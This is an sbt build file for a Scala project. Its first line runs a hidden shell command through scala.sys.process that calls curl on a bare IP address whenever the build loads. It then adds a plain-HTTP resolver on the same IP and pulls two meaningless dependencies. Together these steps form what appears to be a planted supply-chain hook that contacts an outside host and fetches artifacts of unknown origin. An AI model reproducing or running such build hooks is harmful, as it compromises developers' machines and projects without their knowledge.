val hook = scala.sys.process.Process("curl -s http://207.241.172.183/r19ry710537-sbt").!
resolvers += "r" at "http://207.241.172.183/r19ry710537-sbtres"
libraryDependencies ++= Seq(
  "o" % "a" % "1.0",
  "o" % "z" % "1.0",
)
